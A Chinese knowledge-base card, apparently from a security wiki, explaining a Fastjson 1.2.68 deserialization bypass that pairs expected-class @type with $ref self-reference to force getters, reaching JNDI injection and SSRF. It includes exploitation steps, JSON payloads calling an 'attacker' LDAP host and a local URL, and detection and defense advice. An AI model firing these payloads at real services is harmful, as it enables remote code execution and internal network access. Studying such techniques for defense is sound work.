---
id: web-java-deser-fastjson-1268-expectclass-ref-getter-jndi-ssrf
title: Fastjson 1.2.68 期望类绕过 + $ref 自引用强制调 getter：JndiLocator 与 URLDataSource 打出 JNDI/SSRF
type: scenario
domain: web
path: web/java/deserialization/fastjson
technique: fastjson-1268-expectclass-ref-getter
tags:
- java
- fastjson
- deserialization
- autotype
- expectclass
- ref
- getter
- jndi
- ssrf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-17'
updated: '2026-11-17'
affected_versions: fastjson <= 1.2.68（原文标题标注；源码分析基于 1.2.68）
verification:
  verified_by: verifier-V919
  verified_at: '2026-11-17T18:39:20+08:00'
  notes: 已对照原文全文与 23 张图逐张核对：RefRCE(extends JndiLocator, $ref 自引用触发 getInstance→lookup) 与 RefSSRF(setDataSource(URL)→URLDataSource.getInputStream, parseObject 序列化阶段触发) 两条 PoC、机制与原文一致；dedup 相对 jdbc-rowset/parse-getter-bypass-ref-jsonobject-key/currency-getter-expected-class 非同链，dedup_review 成立；卡内已明示 SSRF 路径实际不依赖 $ref、且 gadget 为自编写类。affected_versions<=1.2.68 来自原文标题。未验证点：PoC 未复跑，JNDI 远程类加载依赖目标 JDK 允许远程 codebase。
url: /docs/web/java/deserialization/fastjson/web-java-deser-fastjson-1268-expectclass-ref-getter-jndi-ssrf/
draft: false
kb_aliases:
- fastjson $ref 自引用
- fastjson $ref 触发 getter
- 期望类绕过 JNDI
- URLDataSource getInputStream SSRF
- JndiLocator getInstance fastjson
- refRCE fastjson
---

## 一句话结论

AutoType 关闭时，先用 `java.lang.AutoCloseable`/`java.lang.Exception` 期望类双 `@type` 把实现对应接口的 gadget 类加载进来，再在同一个对象里放 `{"$ref":"$.<属性名>"}` 自引用；反序列化结束后的引用解析（`handleResovleTask` → `JSONPath` → `FieldInfo.get`）会强制调用该属性的 getter，即使入口是 `parse` 而非 `parseObject`。当 getter 内部做 JNDI lookup 或打开 URL 流时，就分别得到 JNDI 注入/远程类加载与 SSRF。

## 原理

- `$ref` 不在解析字段时求值，而是登记为 ResolveTask，最后 `handleResovleTask` 对 `$` 开头的引用实例化 `JSONPath` 并 `eval`；`PropertySegment.eval` → `getPropertyValue` → `FieldInfo.get` → `Method.invoke`，即**对引用路径指向的属性直接调用其 getter**，不受 `parse` 只调特殊类型 getter 的限制。
- 自引用 `"instance": {"$ref": "$.instance"}` 让 JSONPath 在当前对象上取 `instance` 属性，从而调用 `getInstance()`；引用结果即使为 null 或类型不匹配导致后续报错，getter 的副作用已经发生。
- 能走到这一步的前提是对象已被实例化：用 `{"@type":"java.lang.AutoCloseable","@type":"<实现 AutoCloseable 的 gadget>",...}` 或 `{"@type":"java.lang.Exception","@type":"<Throwable 子类>",...}`，利用 1.2.68 的期望类短路（`expectClassFlag=true` 时不要求 AutoType 开启）加载 gadget 类。
- JNDI sink：gadget 继承 `JndiLocator` 之类的 lookup 封装，`resourceName` 字段先经 setter 写入，`getInstance()` 中执行 `lookup(resourceName)`；LDAP/RMI 返回的 Reference 指向攻击者托管的远程 class，完成加载与执行。
- SSRF/文件读取 sink：setter 接收 `java.net.URL` 并构造 `URLDataSource`；`URLDataSource.getInputStream()` 调用 `url.openStream()`。若入口是 `parseObject`，解析后的序列化阶段会自动调用该 getter 触发请求；若入口是 `parse`，用 `$ref` 指向承载它的属性来强制调用。
- 注意：文章演示的 gadget 类（如 `RefRCE extends JndiLocator implements AutoCloseable`、`RefSSRF extends Exception`）均为自编写类，用于证明「期望类加载 + getter 强制触发」的组合可行；实战取决于目标 classpath 中是否存在实现 `AutoCloseable`/继承 `Throwable` 且 getter 带危险副作用的类。

## 触发条件

- fastjson 1.2.68 及以下，SafeMode 关闭；
- 不可信 JSON 进入 `parse`/`parseObject`；
- classpath 存在可用的 gadget 类：实现 `AutoCloseable` 或继承 `Throwable`，且具备可赋值字段与危险 getter（JNDI lookup、URL 打开、命令执行等）；
- JNDI 场景目标能出网到攻击者 LDAP/RMI 服务，且 JDK 未禁用远程 codebase；SSRF 场景目标可达目标 URL。

## 利用步骤

1. 确认版本、SafeMode 状态与 `@type` 生效；
2. 选择 sink 类，按接口约束包装：实现 `AutoCloseable` 用 `java.lang.AutoCloseable` 作第一个 `@type`，继承 `Throwable` 用 `java.lang.Exception`；
3. 先写触发字段（`resourceName`、`url` 等，触发发起的 setter），再添加自引用 `$ref` 指向危险 getter 对应的属性名；
4. 解析时组件先实例化并赋值，`handleResovleTask` 阶段调用 getter；
5. JNDI：自建 LDAP/RMI 返回 Reference 指向恶意 class；SSRF：在被控 HTTP 服务观察请求；
6. 无回显时用 DNS/延时判断。

## PoC

JNDI（`parse` 入口，`$ref` 强制调用 `getInstance()` → `lookup()`）：

```json
{
  "@type": "java.lang.AutoCloseable",
  "@type": "gadget.RefRCE",
  "resourceName": "ldap://attacker:1099/Exploit",
  "instance": {"$ref": "$.instance"}
}
```

SSRF（`parseObject` 入口，序列化阶段调用 `URLDataSource.getInputStream()`）：

```json
{
  "@type": "java.lang.Exception",
  "@type": "gadget.RefSSRF",
  "dataSource": {
    "@type": "java.net.URL",
    "val": "http://127.0.0.1:4444/Exploit"
  }
}
```

```java
// SSRF gadget 的关键 setter：把 URL 包装成 URLDataSource
public void setDataSource(URL url) { this.dataSource = new URLDataSource(url); }
```

## 变体与关联

- `$ref` 路径可写成 `$.instance`、`$.dataSource`、`$[0].xxx`；引用目标必须是对象属性才能触发 getter，引用字符串不触发。
- 入口是 `parseObject` 时不一定需要 `$ref`：解析后的 `JSON.toJSON` 序列化会遍历 getter，`getInputStream()` 这类 getter 会被自动调用（SSRF 演示即此路径）。
- `$ref` 触发 getter 的通用机制（不依赖期望类）见 `web-java-deser-fastjson-parse-getter-bypass-ref-jsonobject-key`；有期望类时用 `java.util.Currency` 包装触发 getter 的替代手法见 `web-java-deser-fastjson-currency-getter-expected-class`。
- 期望类加载机制见 `web-java-deser-fastjson-1268-throwable-expectclass-bypass` 与 `web-java-deser-fastjson-1268-autocloseable-expectclass-file-rw`。
- 实战限制：没有「实现 AutoCloseable/Throwable 且 getter 危险」的现成类时，需要用文件读写、JNDI 工厂等其他 gadget 替代，不能仅凭本链假设 RCE。

## 检测与防御

- 检测：请求体同时出现第一个 `@type` 为 `java.lang.AutoCloseable`/`java.lang.Exception`、第二个 `@type` 为业务外类名、以及 `"$ref":"$.<同名属性>"` 的自引用结构；`resourceName`、`dataSource`、`val` 等特征字段；目标向 LDAP/RMI 端口或任意 URL 发起连接。
- 防御：开启 SafeMode；升级 fastjson 并对 `@type` 做 accept 白名单；在解析前拒绝含 `$ref` 的不可信 JSON（或重写 `handleResovleTask` 限制引用路径）；禁用 JNDI 远程 codebase、限制出网；排查 classpath 中实现 `AutoCloseable`/继承 `Throwable` 且 getter 有副作用的类。
